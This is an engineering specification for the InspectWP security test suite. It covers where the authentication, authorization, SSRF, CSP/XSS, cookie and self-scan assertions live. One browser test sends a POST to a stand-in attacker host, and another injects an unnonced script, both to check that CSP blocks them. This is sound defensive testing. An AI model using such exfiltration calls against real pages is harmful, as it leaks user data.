# InspectWP - Security Testing

**Project:** InspectWP  
**Document:** Security Testing  
**Version:** 1.0  
**Status:** Approved  
**Owner:** Engineering Team  
**Last Updated:** 31 July 2026

---

# 1. Purpose

`../08_SECURITY/VERIFICATION.md` owns **which** security assertions exist and **why**. This document owns **how they run**: where each lives in the suite, which harness executes it, and how the shared corpora are wired in.

The division is stated in `../08_SECURITY/VERIFICATION.md` §3.4 and repeated here because the temptation is to duplicate. An assertion separated from the threat it addresses becomes a test nobody understands, and a test nobody understands is deleted the first time it fails inconveniently.

Roughly 340 assertions across five harnesses, running in under six minutes.

---

# 2. Scope

## In Scope

- Placement of security assertions across levels
- Corpus wiring
- Authentication and JWT assertions
- Authorization and cross-tenant assertions
- Input validation and SSRF assertions
- Output encoding and XSS assertions
- Browser-only assertions
- Static analysis gates
- Dependency scanning
- The self-scan gate
- What is not automated

## Out of Scope

| Concern | Authoritative Document |
|---------|------------------------|
| Which assertions exist and why | `../08_SECURITY/VERIFICATION.md` |
| Threat model | `../08_SECURITY/SECURITY_ARCHITECTURE.md` |
| Control specifications | The rest of `../08_SECURITY/` |
| Pipeline configuration | `CI_PIPELINE.md` |
| Corpus contents | `TEST_DATA.md` §9 |

---

# 3. Placement

Security tests are not a layer above end-to-end. They exist at whichever level the control lives.

```
Static analysis        11 gates           authoring time · CI_PIPELINE.md §6
      │
Unit                   ~120 assertions    validators · encoders · redactors · JWT
      │
Integration            ~70 assertions     roles · locks · atomicity · segmentation
      │
API contract           ~110 assertions    generated sweeps · headers · errors
      │
Browser                ~30 assertions     CSP · cookies · no-script-executed
      │
Self-scan              release gate       InspectWP scans InspectWP
```

## 3.1 Why Placement Follows the Control

`TEST_STRATEGY.md` §3.2's heuristic applies unchanged: write the test at the lowest level that would fail if the control were removed.

Deleting the URL validator breaks a unit test. Deleting the audit-table `UPDATE` restriction breaks only an integration test against real PostgreSQL. Deleting the CSP breaks only a browser test. Putting all three at browser level would make the suite twenty times slower and no more informative.

## 3.2 A Control Can Need Two Levels

Encoders are the standing example. `../08_SECURITY/OUTPUT_ENCODING.md` §13 lists nine destinations, and each encoder is unit-tested against the injection corpus.

That proves the transformation. It does not prove the property — `../08_SECURITY/XSS.md` §14.1 notes that double-encoded and SVG vectors produce output that looks escaped and executes anyway. So the same corpus runs again at §7 in a real browser.

Neither level substitutes for the other, and the reason is worth stating rather than leaving as apparent duplication.

---

# 4. Authentication and JWT

`../08_SECURITY/AUTHENTICATION.md` §13, `../08_SECURITY/JWT.md` §12, `../08_SECURITY/PASSWORD_POLICY.md` §12.

## 4.1 Distribution

| Group | Level | Count |
|-------|-------|------:|
| Token structure, claims, signature, `typ`, `kid` | Unit | 24 |
| Argon2 parameters, floor, upgrade, thread pool | Unit | 12 |
| Corpus-driven password policy | Unit | 7 |
| Denylist, revocation, fail-closed | Integration | 9 |
| Reset token lifecycle | Integration | 6 |
| Response uniformity, cookie attributes | API | 15 |
| Timing uniformity | Unit, statistical | 2 |
| Cross-site cookie behaviour | Browser | 3 |

## 4.2 Timing Uniformity Needs Statistical Treatment

```python
def test_known_and_unknown_email_login_latency_are_indistinguishable():
    known   = [time_login("exists@example.com", "wrong") for _ in range(60)]
    unknown = [time_login("nobody@example.com", "wrong") for _ in range(60)]

    # Compare distributions, not single samples
    ratio = statistics.median(known) / statistics.median(unknown)
    assert 0.85 < ratio < 1.15, f"Timing ratio {ratio:.2f} discloses account existence"
```

`../08_SECURITY/AUTHENTICATION.md` §4.4's dummy-hash control. A single-sample comparison is noise, and a test that fails intermittently gets disabled — which `TEST_STRATEGY.md` §11 identifies as worse than not having it.

Medians rather than means, because a single slow sample from CI scheduling would skew a mean.

## 4.3 The Dummy Hash Parameter Assertion

```python
def test_dummy_hash_uses_current_parameters():
    params = parse_phc(_DUMMY_HASH)
    assert params.memory_cost == settings.ARGON2_MEMORY_COST
    assert params.time_cost == settings.ARGON2_TIME_COST
    assert params.parallelism == settings.ARGON2_PARALLELISM
```

The second-order leak in `../08_SECURITY/AUTHENTICATION.md` §4.4: raising Argon2 parameters without regenerating the dummy hash makes the known and unknown paths diverge in cost again.

The hash is generated at startup from configuration, so this should always pass — and it is asserted because a future refactor could cache it across a parameter change, which would reintroduce the leak silently.

## 4.4 The Refresh Reuse Assertion

```python
async def test_refresh_reuse_revokes_the_family_and_audits(client, db):
    rt1 = await login_and_get_refresh(client)
    rt2 = await refresh(client, rt1)

    replay = await refresh(client, rt1)          # rt1 was consumed

    assert replay.status_code == 401
    assert (await refresh(client, rt2)).status_code == 401   # descendant dead too
    assert await audit_contains(db, "auth.refresh_reuse_detected")
```

`../08_SECURITY/AUTHENTICATION.md` §6.5. Three properties in one test because they are one behaviour: the replay fails, the family dies, and the event is recorded.

Asserting the audit event matters — without it the revocation could be silent, and `../08_SECURITY/AUDIT_LOGGING.md` §10.2 alerts on any occurrence.

## 4.5 Fail-Closed Is Asserted Alongside Fail-Open

`INTEGRATION_TESTING.md` §6.4 holds both. Listed here because the asymmetry is deliberate and a suite covering one half would read as an inconsistency rather than a decision.

`../08_SECURITY/JWT.md` §9.6: the denylist fails closed because a missed revocation check is an authentication bypass, while a missed rate limit is a capacity problem.

---

# 5. Authorization

`../08_SECURITY/AUTHORIZATION.md` §15.

## 5.1 The Generated Cross-Tenant Sweep

`API_TESTING.md` §11 implements it. The security-relevant details:

| Property | Mechanism |
|----------|-----------|
| Covers every tenant-scoped route | Enumerated from the FastAPI application |
| A new route is covered on registration | No per-endpoint test to forget |
| **An unclassified route fails the build** | Forces the decision at authoring time |
| Administrators are included | No exemption in the sweep |

## 5.2 Client Rules Have Server Counterparts

```python
@pytest.mark.parametrize("field,invalid_value", ZOD_REJECTED_VALUES)
async def test_every_client_rejected_value_is_also_server_rejected(client, field, invalid_value):
    r = await client.post("/api/v1/websites",
                          json={**valid_payload(), field: invalid_value}, headers=auth())
    assert r.status_code == 422
```

`../08_SECURITY/INPUT_VALIDATION.md` §4.1: client validation has no security value. This asserts that no rule exists *only* on the client — the failure mode where a URL check lives in Zod and is assumed to be enforced.

The parametrization source is derived from the Zod schemas, so a new client rule without a server counterpart fails immediately.

## 5.3 Property-Based Filter Safety

`API_TESTING.md` §9.3. `../08_SECURITY/AUTHORIZATION.md` §9.1's invariant — filters narrow, never widen — is a property, and enumerated combinations test only the ones someone imagined.

## 5.4 Ownership Predicate Placement

```python
async def test_tenant_queries_apply_ownership_before_limit(db, query_log):
    await client.get("/api/v1/findings?page_size=10", headers=auth())

    sql = query_log.last()
    assert "owner_id" in sql
    assert sql.index("owner_id") < sql.index("LIMIT")
```

`../08_SECURITY/AUTHORIZATION.md` §5.4: ownership as a query predicate rather than a post-filter is what makes pagination and filtering safe by construction.

Inspecting the emitted SQL is closer to implementation than this suite usually goes, and it is justified: the post-filter form produces correct single-page results while breaking cursor stability, so no black-box test distinguishes them reliably.

---

# 6. Input Validation and SSRF

`../08_SECURITY/INPUT_VALIDATION.md` §12.

## 6.1 The URL Corpus at Four Entry Points

```python
ENTRY_POINTS = [
    validate_website_registration,
    validate_verification_target,
    validate_scan_target,
    validate_webhook_endpoint,
]

@pytest.mark.parametrize("entry", ENTRY_POINTS)
@pytest.mark.parametrize("case", load_corpus("urls"))
def test_url_corpus_at_every_entry_point(entry, case, stub_resolver):
    stub_resolver.configure(case)
    if case.expect == "rejected":
        with pytest.raises(ValidationError):
            entry(case.payload)
    else:
        entry(case.payload)
```

The cross product is the point. `../08_SECURITY/INPUT_VALIDATION.md` §12.1: separate corpora per entry point is how one path acquires a gap the others do not have, and the path that acquires it is usually the newest one.

## 6.2 Scan-Time Re-Validation

`INTEGRATION_TESTING.md` §8.5 asserts the DNS-drift case — a hostname public at registration and private at scan time must fail with `target_now_private`.

`../08_SECURITY/INPUT_VALIDATION.md` §6.6's stage 4, and the one that makes every earlier stage durable rather than a formality an attacker waits out.

## 6.3 The Compensating Control Is Asserted, Not the Gap

`../08_SECURITY/VERIFICATION.md` §12.2: DNS rebinding cannot be fully closed without breaking TLS SNI and virtual hosting.

So what gets asserted is network segmentation — `INTEGRATION_TESTING.md` §8.6 verifies a scanner worker cannot open a connection to `postgres` or `redis`. That is the control that actually contains the window, and asserting it is more useful than an unwinnable test of the race itself.

## 6.4 Static Assertions Over the Schema Surface

```python
def test_no_string_field_lacks_a_maximum_length():
    for model in all_request_models():
        for name, field in model.model_fields.items():
            if field.annotation is str:
                assert has_max_length(field), f"{model.__name__}.{name} is unbounded"

def test_no_request_model_permits_extra_fields():
    for model in all_request_models():
        assert model.model_config.get("extra") == "forbid", model.__name__
```

Introspection over the loaded application rather than a grep, per `../08_SECURITY/VERIFICATION.md` §5.3. Introspection finds inherited and dynamically constructed fields that text search would miss.

---

# 7. Browser-Only Assertions

The assertions that exist nowhere else. `FRONTEND_TESTING.md` §12 lists them; this is how they run.

## 7.1 The Nonce Assertion

```typescript
test('an injected script without the nonce does not execute', async ({ page }) => {
  const executed: string[] = []
  page.on('console', m => { if (m.text() === 'INJECTED') executed.push(m.text()) })

  await page.goto('/dashboard')
  await page.evaluate(() => {
    const s = document.createElement('script')
    s.textContent = 'console.log("INJECTED")'
    document.body.appendChild(s)          // no nonce
  })

  expect(executed).toEqual([])
})
```

`../08_SECURITY/HEADERS.md` §5.3. Asserts the CSP is enforced rather than merely present in a header — a policy with a syntax error is present and inert.

## 7.2 The Nonce Varies Per Request

```typescript
test('the CSP nonce differs between page loads', async ({ page }) => {
  const nonces = []
  for (let i = 0; i < 2; i++) {
    const r = await page.goto('/dashboard')
    nonces.push(extractNonce(r!.headers()['content-security-policy']))
  }
  expect(nonces[0]).not.toBe(nonces[1])
  expect(nonces[0].length).toBeGreaterThanOrEqual(22)   // ≥128 bits base64
})
```

`../08_SECURITY/HEADERS.md` §5.9: a reused nonce is equivalent to `'unsafe-inline'` for anyone who has seen it once.

## 7.3 The Exfiltration Boundary

```typescript
test('a fetch to an external origin is blocked', async ({ page }) => {
  await page.goto('/dashboard')
  const blocked = await page.evaluate(async () => {
    try { await fetch('https://attacker.example/x', { method: 'POST', body: 'data' }); return false }
    catch { return true }
  })
  expect(blocked).toBe(true)
})
```

`../08_SECURITY/HEADERS.md` §5.6's `connect-src`. The control that means script execution does not imply data exfiltration — `../08_SECURITY/XSS.md` §11.3.

## 7.4 The Cross-Site Cookie Pair

Both directions, per `FRONTEND_TESTING.md` §12.1.

```typescript
test('the refresh cookie is withheld on cross-site navigation', async ({ page, context }) => {
  await login(page)
  const sent: boolean[] = []
  page.on('request', r => {
    if (r.url().includes('/auth/refresh')) sent.push('cookie' in r.headers())
  })

  await page.goto(EXTERNAL_ORIGIN)
  await page.getByRole('link', { name: 'Go to InspectWP' }).click()

  expect(sent.filter(Boolean).length).toBe(0)
})

test('arriving from an external link still yields an authenticated session', async ({ page }) => {
  await login(page)
  await page.goto(EXTERNAL_ORIGIN)
  await page.getByRole('link', { name: 'Go to InspectWP' }).click()

  await expect(page.getByRole('heading', { name: 'Dashboard' })).toBeVisible()
  await expect(page.getByRole('heading', { name: 'Sign in' })).not.toBeVisible()
})
```

`../08_SECURITY/CSRF.md` §5.4's trade. Asserting only the first would let the second regress into a login prompt for anyone arriving from an email — which is the cost of `SameSite=Strict` that `../05_FRONTEND/AUTH_FLOW.md` §7 absorbs.

## 7.5 Token Storage

```typescript
test('the access token never reaches persistent storage', async ({ page }) => {
  await login(page)
  const found = await page.evaluate(() => {
    const all = [...Object.values(localStorage), ...Object.values(sessionStorage)].join('|')
    return /eyJ[A-Za-z0-9_-]{10,}/.test(all)      // a JWT-shaped string anywhere
  })
  expect(found).toBe(false)
})
```

Pattern-matching all of storage rather than checking one key, because a future change might store the token inside a serialized state blob — `UNIT_TESTING.md` §9.5 makes the same choice.

## 7.6 The Hostile-Evidence Report

`FRONTEND_TESTING.md` §11.3, flow 30. Asserts no execution **and** no outbound request, because a blocked exfiltration still means something tried, and catching the attempt is what proves the policy is doing work.

## 7.7 Report Downloads Are Attachments

```typescript
test('an HTML report downloads rather than rendering inline', async ({ page }) => {
  const [download] = await Promise.all([
    page.waitForEvent('download'),
    page.getByRole('button', { name: 'Download HTML' }).click(),
  ])
  expect(download.suggestedFilename()).toMatch(/\.html$/)
})
```

`../08_SECURITY/HEADERS.md` §6.4: `inline` would render scanned-site content in our origin's security context. A download event firing rather than a navigation is the observable proof.

---

# 8. Static Analysis Gates

`../08_SECURITY/VERIFICATION.md` §5's eleven gates. `CI_PIPELINE.md` §6 configures them.

| Gate | Mechanism |
|------|-----------|
| Query interpolation | AST analysis over query construction |
| Unannotated `text()` | AST plus comment inspection |
| Unbounded string field | Pydantic introspection |
| Permissive request model | Pydantic introspection |
| Dangerous HTML | ESLint rule |
| DOM sinks | ESLint rule |
| Escape disabling in templates | Pattern match over template files |
| State-changing `GET` | AST analysis over route handlers |
| Provider reachability from the API | Dependency graph walk |
| Context source declaration | Decorator introspection |
| Secret scanning | Entropy and pattern scan, full history |

## 8.1 Gates Fire in the Pull Request

`TEST_STRATEGY.md` §4.1: a gate that fires in the pull request reaches the author while they still hold the context, which is when a fix is cheapest and most likely to be correct.

A test suite catches the same mistake only if someone wrote a test for the new code — precisely the case where the mistake is most likely.

## 8.2 Three Gates Use Introspection Rather Than Text Search

`../08_SECURITY/VERIFICATION.md` §5.3. Where the property concerns the assembled system rather than its source text, the assertion runs against the assembled system.

The provider-reachability gate is the clearest case: it walks the FastAPI dependency graph to find a provider client reachable through three layers of indirection, which no grep would find.

---

# 9. Dependency and Supply Chain

`../08_SECURITY/VERIFICATION.md` §10.

| Scope | Cadence | Gates |
|-------|---------|:-----:|
| Python dependencies | Every push, plus daily | Yes |
| Node dependencies | Every push, plus daily | Yes |
| Container base images | Every build, plus weekly | Yes |

## 9.1 Daily Matters More Than Per-Push

A dependency becomes vulnerable when a disclosure is published, not when the code changes. Per-push scanning finds what was already known; daily finds what became known since the last commit.

## 9.2 This Is the Primary Supply-Chain Control

`../08_SECURITY/HEADERS.md` §5.3 and `../08_SECURITY/XSS.md` §8.3: `strict-dynamic` means a nonce-bearing script can load any script it chooses, so the CSP does not protect against a compromised dependency.

Pinning and scanning are therefore the control rather than a supplement. Someone reading only the CSP section might conclude otherwise, which is why the dependency is stated in both places.

## 9.3 Exceptions Need an Owner and a Date

A documented exception naming why the vulnerability does not apply, who approved it, and when it will be revisited. `TEST_STRATEGY.md` §7.6's general rule.

An unexplained suppression is an unpatched vulnerability with a checkbox.

---

# 10. The Self-Scan Gate

`../08_SECURITY/VERIFICATION.md` §4 and `TEST_STRATEGY.md` §7.3.

## 10.1 How It Runs

```
Release candidate deployed to staging
      │
      ▼
Register staging domains as websites in a dedicated internal account
      │
      ▼
Run a full scan against app.staging · api.staging · docs.staging
      │
      ▼
Any Critical or High finding?
      │
      ├── yes ──► release blocked · the finding is recorded in the platform
      │
      └── no  ──► Medium and Low tracked as issues · release proceeds
```

## 10.2 The Same Severity Model as Customers

`../00_OVERVIEW/01_PRD.md` §9's risk levels, unmodified. Holding the platform to a laxer standard than its own recommendations is the failure the gate exists to prevent.

## 10.3 It Runs Against Staging, Which Constrains Staging

`../08_SECURITY/VERIFICATION.md` §4.3: production runs the previous release, so scanning it verifies the wrong thing.

The consequence is an infrastructure requirement rather than a testing one — staging must match production for headers, TLS, cookie attributes, and exposed paths. `../10_DEPLOYMENT/PRODUCTION_CHECKLIST.md` records it, and `TEST_STRATEGY.md` §5.1 explains why: a staging environment with a self-signed certificate would fail the gate for reasons unrelated to the release, and the gate would be disabled within a month.

## 10.4 Findings Against Ourselves Are Real Findings

Recorded in the platform with the same severity, the same knowledge base entry, and the same remediation guidance a customer receives.

Not a separate checklist format. It means the tooling gets exercised on a case its authors care about, which surfaces usability defects in the finding presentation that no synthetic fixture would.

---

# 11. What Is Not Automated

`../08_SECURITY/VERIFICATION.md` §11 and §12. Repeated in summary because a suite that appears comprehensive invites the belief that green means correct.

## 11.1 Manual Procedures

| Procedure | Cadence | Owner |
|-----------|---------|-------|
| Storage credentials cannot list the bucket | Quarterly | Infrastructure |
| Backup restore into an isolated environment | Quarterly | Infrastructure |
| The backup key is absent from the backup host | Quarterly | Infrastructure |
| Signing key rotation, end to end | Quarterly | Security |
| Storage key rotation via rewrapping | Annually | Security |
| Environment fingerprint comparison | Per deployment | Release |
| Argon2 parameter review | Annually | Security |
| Threat model review | Semi-annually | Security |
| Incident response tabletop | Semi-annually | Security |
| Production access review | Quarterly | Security |

## 11.2 Controls That Cannot Be Fully Verified

`../08_SECURITY/VERIFICATION.md` §12's seven, each with a compensating measure asserted instead:

| Limit | What Is Asserted Instead |
|-------|-------------------------|
| Type gates prove execution, not quality | The evaluation suite measures grounding accuracy |
| DNS rebinding cannot be closed | Worker egress restriction |
| Credential stuffing is not preventable | Breached-password rejection; aggregate alerting |
| CSS injection remains possible | `img-src` and `connect-src` bound the channels |
| The report artifact permits inline script | `connect-src 'none'`; three escaping layers |
| Redaction is pattern-based | Two passes; the 4 KiB bound; the corpus grows |
| No secret-access audit trail in Phase 1 | The quarterly access review |

## 11.3 The Tabletop Is the Only Test of the Human Path

`../08_SECURITY/VERIFICATION.md` §11.2. Every automated assertion tests a technical control; none tests whether the on-call engineer can find the runbook, whether the escalation contact answers, or whether anyone knows where the external audit chain head is recorded.

That is the procedure most likely to be skipped and the one whose absence is discovered at the worst moment.

---

# 12. Rules

| Rule |
|------|
| `../08_SECURITY/VERIFICATION.md` owns which assertions exist; this document owns how they run |
| Assertions are placed at the lowest level that would fail without the control |
| A control needing two levels gets two, with the reason stated |
| Encoders are unit-tested **and** browser-asserted |
| Timing assertions compare distributions using medians |
| The dummy hash's parameters are asserted against configuration |
| Refresh reuse asserts rejection, family revocation, and the audit event together |
| Fail-open and fail-closed are both asserted |
| The cross-tenant sweep is generated; an unclassified route fails the build |
| Administrators are included in the sweep with no exemption |
| Every client-side rejection is asserted server-side |
| Filter safety is property-based |
| Ownership predicate placement is asserted from the emitted SQL |
| The URL corpus runs at all four entry points as a cross product |
| Network segmentation is asserted as the rebinding compensating control |
| Schema-surface gates use introspection, not text search |
| CSP enforcement is asserted in a browser, not from the header |
| The nonce is asserted to vary and to carry ≥128 bits |
| Cross-site cookie behaviour is asserted in both directions |
| Token storage is asserted by pattern across all of storage |
| The hostile-evidence report asserts no execution and no request |
| Static gates fire in the pull request |
| Dependency scanning runs daily, not only on push |
| Pinning and scanning are the primary supply-chain control |
| Every dependency exception names an owner, reason, and date |
| The self-scan uses the product's own severity model |
| Self-scan findings are recorded as findings in the platform |
| Manual procedures and unverifiable controls are stated explicitly |

---

# 13. Summary

This document is deliberately thin on *why* and thick on *where*. The reasoning for every security assertion lives in `../08_SECURITY/`, adjacent to the threat it addresses, because an assertion separated from its rationale becomes a test nobody understands — and a test nobody understands is deleted the first time it fails inconveniently.

Placement follows the control, which keeps the suite fast. Deleting the URL validator breaks a unit test; deleting the audit-table `UPDATE` restriction breaks only an integration test against real PostgreSQL; deleting the CSP breaks only a browser test. Pushing all three to browser level would make the suite twenty times slower and no more informative. The one deliberate duplication is encoders, tested at unit level for the transformation and again in a browser for the property — and the reason is stated so it does not read as redundancy: double-encoded and SVG vectors produce output that satisfies an entity-presence check while still executing.

Three assertions are shaped by failure modes rather than by the control's description. Timing uniformity compares **distributions using medians**, because a single-sample comparison is noise and an intermittently failing test gets disabled, which is worse than not having it. Ownership predicate placement is asserted from the emitted SQL — closer to implementation than this suite usually goes, and justified because the post-filter form produces correct single-page results while silently breaking cursor stability, so no black-box test distinguishes them. And token storage is asserted by pattern-matching all of `localStorage` and `sessionStorage` rather than checking a named key, because a future change might tuck the token inside a serialized state blob.

Two assertions cover the *cost* of a control rather than the control itself. Cross-site cookie behaviour is asserted in both directions: `SameSite=Strict` withholds the cookie, which is the CSRF defence, and a user arriving from an external link must still land authenticated — assert only the first and the second regresses into a login prompt for everyone who clicks a link in an email. Similarly, the hostile-evidence report asserts no script executed *and* no outbound request was attempted, because a blocked exfiltration still means something tried, and catching the attempt is what proves the policy is working rather than merely configured.

One assertion tests a compensating control instead of the gap it compensates for. DNS rebinding cannot be closed in application code without breaking TLS SNI, so what gets asserted is that a scanner worker cannot open a connection to `postgres` — the network segmentation that contains the window.

Finally, §11 restates what is not automated. That repetition is intentional: a suite of 340 green assertions invites the belief that coverage is exhaustive, and the tabletop exercise remains the only test of whether the on-call engineer can find the runbook, whether the escalation contact answers, and whether anyone remembers where the external audit chain head is recorded.

---

# 14. Related Documents

- `README.md`
- `TEST_STRATEGY.md`
- `TEST_DATA.md`
- `UNIT_TESTING.md`
- `INTEGRATION_TESTING.md`
- `API_TESTING.md`
- `FRONTEND_TESTING.md`
- `REGRESSION_TESTING.md`
- `CI_PIPELINE.md`
- `../00_OVERVIEW/01_PRD.md`
- `../05_FRONTEND/AUTH_FLOW.md`
- `../08_SECURITY/VERIFICATION.md`
- `../08_SECURITY/SECURITY_ARCHITECTURE.md`
- `../08_SECURITY/AUTHENTICATION.md`
- `../08_SECURITY/AUTHORIZATION.md`
- `../08_SECURITY/JWT.md`
- `../08_SECURITY/PASSWORD_POLICY.md`
- `../08_SECURITY/INPUT_VALIDATION.md`
- `../08_SECURITY/OUTPUT_ENCODING.md`
- `../08_SECURITY/XSS.md`
- `../08_SECURITY/CSRF.md`
- `../08_SECURITY/HEADERS.md`
- `../08_SECURITY/AUDIT_LOGGING.md`
- `../10_DEPLOYMENT/PRODUCTION_CHECKLIST.md`

---

# 15. Version History

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 31 July 2026 | Initial Security Testing specification |
